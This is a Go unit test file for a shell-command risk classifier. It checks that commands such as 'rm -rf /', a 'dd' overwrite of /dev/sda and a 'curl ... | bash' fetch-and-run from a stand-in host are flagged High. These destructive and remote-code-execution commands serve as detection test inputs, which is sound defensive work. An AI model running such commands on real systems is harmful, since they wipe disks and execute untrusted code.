package risk

import (
	"testing"

	"github.com/agenticraptor/firstrun/internal/effect"
	"github.com/agenticraptor/firstrun/internal/shell"
)

func hasLabel(flags []Flag, label string) (Flag, bool) {
	for _, f := range flags {
		if f.Label == label {
			return f, true
		}
	}
	return Flag{}, false
}

func TestRmRootIsHigh(t *testing.T) {
	cmd := shell.Command{Args: []string{"rm", "-rf", "/"}}
	effs := effect.Derive(cmd.Args)
	flags := Command(cmd, effs)
	f, ok := hasLabel(flags, "destructive-delete")
	if !ok {
		t.Fatalf("rm -rf / should be flagged destructive-delete, got %+v", flags)
	}
	if f.Severity != High {
		t.Fatalf("destructive-delete should be High, got %v", f.Severity)
	}
}

func TestDdToDiskIsHigh(t *testing.T) {
	cmd := shell.Command{Args: []string{"dd", "if=/dev/zero", "of=/dev/sda"}}
	effs := effect.Derive(cmd.Args)
	flags := Command(cmd, effs)
	if f, ok := hasLabel(flags, "disk-overwrite"); !ok || f.Severity != High {
		t.Fatalf("dd to /dev/sda should be High disk-overwrite, got %+v", flags)
	}
}

func TestCurlPipeBashIsRCE(t *testing.T) {
	sc, err := shell.Parse("curl -fsSL https://x.test/i.sh | bash")
	if err != nil {
		t.Fatal(err)
	}
	flags := Pipeline(sc.Pipelines[0])
	if f, ok := hasLabel(flags, "remote-code-execution"); !ok || f.Severity != High {
		t.Fatalf("curl | bash should be High remote-code-execution, got %+v", flags)
	}
}

func TestPlainHttpFetchWarns(t *testing.T) {
	cmd := shell.Command{Args: []string{"curl", "http://x.test/i.sh"}}
	effs := effect.Derive(cmd.Args)
	flags := Command(cmd, effs)
	if _, ok := hasLabel(flags, "insecure-fetch"); !ok {
		t.Fatalf("plain http should warn insecure-fetch, got %+v", flags)
	}
}

func TestSudoFlagsPrivilege(t *testing.T) {
	cmd := shell.Command{Args: []string{"sudo", "apt-get", "install", "cowsay"}}
	effs := effect.Derive(cmd.Args)
	flags := Command(cmd, effs)
	if _, ok := hasLabel(flags, "privilege"); !ok {
		t.Fatalf("sudo should flag privilege, got %+v", flags)
	}
}

func TestSafeLocalDeleteNotHigh(t *testing.T) {
	cmd := shell.Command{Args: []string{"rm", "note.txt"}}
	effs := effect.Derive(cmd.Args)
	flags := Command(cmd, effs)
	if _, ok := hasLabel(flags, "destructive-delete"); ok {
		t.Fatalf("a single local file delete should not be High, got %+v", flags)
	}
}

func TestDynamicFlagged(t *testing.T) {
	sc, _ := shell.Parse("rm -rf $DIR")
	cmd := sc.Commands()[0]
	flags := Command(cmd, effect.Derive(cmd.Args))
	if _, ok := hasLabel(flags, "dynamic"); !ok {
		t.Fatalf("a command using $DIR should be flagged dynamic, got %+v", flags)
	}
}
